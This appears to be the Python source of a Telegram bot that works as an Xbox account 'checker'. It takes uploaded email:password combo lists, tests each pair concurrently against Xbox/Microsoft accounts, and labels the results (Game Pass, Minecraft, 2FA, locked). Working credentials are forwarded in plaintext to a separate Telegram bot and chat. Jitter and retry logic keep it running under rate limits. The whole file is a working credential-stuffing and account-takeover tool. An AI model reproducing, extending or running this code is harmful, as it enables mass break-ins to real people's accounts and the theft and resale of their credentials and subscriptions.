# bot.py
import asyncio, io, random, time, logging, traceback, requests as _rq
from typing import List

from telegram import Update
from telegram.constants import ParseMode
from telegram.error import RetryAfter, TelegramError
from telegram.ext import (Application, ApplicationBuilder, CommandHandler,
                          MessageHandler, ContextTypes, filters)
from telegram.request import HTTPXRequest

import config
from xbox_core import xbox_check_account, parse_combos_from_text, filter_valid_combos

logging.basicConfig(format="%(asctime)s %(levelname)s %(name)s %(message)s", level=logging.INFO)
log = logging.getLogger("xbox-bot")

file_queue: asyncio.Queue = asyncio.Queue(maxsize=config.STACK_LIMIT)
stats_lock = asyncio.Lock()
stats = {
    "files_received": 0, "files_checked": 0, "files_rejected": 0,
    "combos_checked": 0, "hits": 0, "started_at": time.time(),
}
monitor_buf: List[str] = []
monitor_lock = asyncio.Lock()

# --- TG Send Helpers ---

async def _send(bot_app: Application, chat_id: int, text: str) -> None:
    for attempt in range(config.SEND_RETRY_MAX):
        try:
            await asyncio.sleep(random.uniform(*config.SEND_JITTER))
            await bot_app.bot.send_message(
                chat_id=chat_id, text=text, parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
            return
        except RetryAfter as e:
            wait = int(getattr(e, "retry_after", 5)) + 1
            log.warning("flood wait %ss on chat %s", wait, chat_id)
            await asyncio.sleep(wait)
        except TelegramError as e:
            log.warning("send failed (%s) attempt %s", e, attempt + 1)
            await asyncio.sleep(2 * (attempt + 1))

def _send_via_bot2(chat_id, text):
    for attempt in range(config.SEND_RETRY_MAX):
        try:
            time.sleep(random.uniform(*config.SEND_JITTER))
            r = _rq.post(
                f"https://api.telegram.org/bot{config.FORWARD_TOKEN}/sendMessage",
                json={"chat_id": chat_id, "text": text,
                      "parse_mode": "HTML",
                      "disable_web_page_preview": True},
                timeout=10)
            if r.status_code == 200: return
            if r.status_code == 429:
                wait = r.json().get("parameters", {}).get("retry_after", 5)
                time.sleep(wait + 1); continue
        except Exception:
            time.sleep(2 * (attempt + 1))

async def forward_hit(bot_app: Application, email: str, password: str, kind: str, data: dict):
    label = {
        "gamepass":  data.get("gp_type") or "Game Pass",
        "minecraft": "Minecraft",
        "gscore":    f"Gamerscore {data.get('gamerscore','0')}",
    }.get(kind, kind)

    text = (
        f"<b>Email</b> - {email}\n"
        f"<b>Password</b> - {password}\n"
        f"<b>Subscription</b> - {label}"
    )
    await asyncio.to_thread(_send_via_bot2, config.FORWARD_CHAT, text)

async def push_monitor(line: str, bot_app: Application):
    async with monitor_lock:
        monitor_buf.append(line)
        if len(monitor_buf) >= config.BATCH_LINES:
            chunk = "\n".join(monitor_buf); monitor_buf.clear()
            asyncio.create_task(_send(bot_app, config.OWNER_ID, f"<pre>{chunk}</pre>"))

# --- Worker ---

async def worker(bot_app: Application, worker_id: int):
    log.info("container %s online", worker_id)
    loop = asyncio.get_running_loop()

    while True:
        try:
            filename, combos = await file_queue.get()
        except asyncio.CancelledError:
            return

        try:
            await _send(bot_app, config.OWNER_ID,
                        f"[C{worker_id}] start <b>{filename}</b> — {len(combos)} combos")

            sem = asyncio.Semaphore(config.THREADS_PER_W)
            hits_this_file = 0

            async def check_one(email, password):
                nonlocal hits_this_file
                async with sem:
                    res = await loop.run_in_executor(
                        None, xbox_check_account, email, password, None
                    )
                kind = res.get("status")
                async with stats_lock:
                    stats["combos_checked"] += 1

                short = {
                    "gamepass": "GP", "minecraft": "MC", "gscore": "GS",
                    "valid": "XB", "hotmail": "HM", "bad": "BAD",
                    "twofa": "2FA", "locked": "LOCK", "error": "ERR",
                }.get(kind, "?")
                await push_monitor(f"[C{worker_id}] {short:>4} {email}:{password}", bot_app)

                if kind in config.FORWARD_KINDS and res.get("data"):
                    await forward_hit(bot_app, email, password, kind, res["data"])
                    hits_this_file += 1
                    async with stats_lock:
                        stats["hits"] += 1

            await asyncio.gather(*(check_one(e, p) for e, p in combos))

            async with stats_lock:
                stats["files_checked"] += 1
            await _send(bot_app, config.OWNER_ID,
                        f"[C{worker_id}] done <b>{filename}</b> — hits {hits_this_file}")

        except asyncio.CancelledError:
            return
        except Exception:
            log.exception("worker %s blew up", worker_id)
            await _send(bot_app, config.OWNER_ID,
                        f"[C{worker_id}] error on <b>{filename}</b>\n"
                        f"<pre>{traceback.format_exc(limit=2)}</pre>")
        finally:
            file_queue.task_done()

async def monitor_flusher(bot_app: Application):
    while True:
        await asyncio.sleep(config.BATCH_SECONDS)
        async with monitor_lock:
            if monitor_buf:
                chunk = "\n".join(monitor_buf); monitor_buf.clear()
                asyncio.create_task(_send(bot_app, config.OWNER_ID, f"<pre>{chunk}</pre>"))

# --- Handlers ---

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID: return
    await update.message.reply_text(
        "Xbox checker online.\nSend a <code>.txt</code> file."
    )

async def cmd_queue(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID: return
    async with stats_lock:
        await update.message.reply_text(
            f"Queue: {file_queue.qsize()}/{config.STACK_LIMIT}\n"
            f"Files checked: {stats['files_checked']}\n"
            f"Combos: {stats['combos_checked']}\n"
            f"Hits: {stats['hits']}\n"
            f"Rejected: {stats['files_rejected']}\n"
            f"Workers: {config.WORKERS}"
        )

async def on_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID: return
    doc = update.message.document
    if not doc or not (doc.file_name or "").lower().endswith(".txt"):
        await update.message.reply_text("Only .txt files.")
        return

    if file_queue.full():
        await update.message.reply_text(f"Stack full ({config.STACK_LIMIT}). Try again shortly.")
        return

    file = await doc.get_file()
    buf = io.BytesIO()
    await file.download_to_memory(buf)
    text = buf.getvalue().decode("utf-8", errors="ignore")
    
    raw_combos = parse_combos_from_text(text)
    if not raw_combos:
        await update.message.reply_text(f"{doc.file_name}: no combos found.")
        async with stats_lock: stats["files_rejected"] += 1
        return

    clean_combos = filter_valid_combos(raw_combos)

    if not clean_combos:
        await update.message.reply_text(f"{doc.file_name}: rejected — no allowed domains found.")
        async with stats_lock: stats["files_rejected"] += 1
        return

    async with stats_lock: stats["files_received"] += 1
    await file_queue.put((doc.file_name, clean_combos))
    await update.message.reply_text(
        f"Queued {doc.file_name} — {len(clean_combos)} valid combos "
        f"(filtered from {len(raw_combos)} raw) "
        f"(queue {file_queue.qsize()}/{config.STACK_LIMIT})"
    )

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID: return
    await update.message.reply_text("Send a .txt file.")

# --- Startup ---

async def post_init(app: Application):
    for i in range(1, config.WORKERS + 1):
        app.create_task(worker(app, i))
    app.create_task(monitor_flusher(app))
    log.info("spawned %s containers + flusher", config.WORKERS)

def main():
    req = HTTPXRequest(connection_pool_size=64)
    app = (ApplicationBuilder()
           .token(config.BOT_TOKEN)
           .request(req)
           .post_init(post_init)
           .build())

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("queue", cmd_queue))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    log.info("polling...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)

if __name__ == "__main__":
    main()
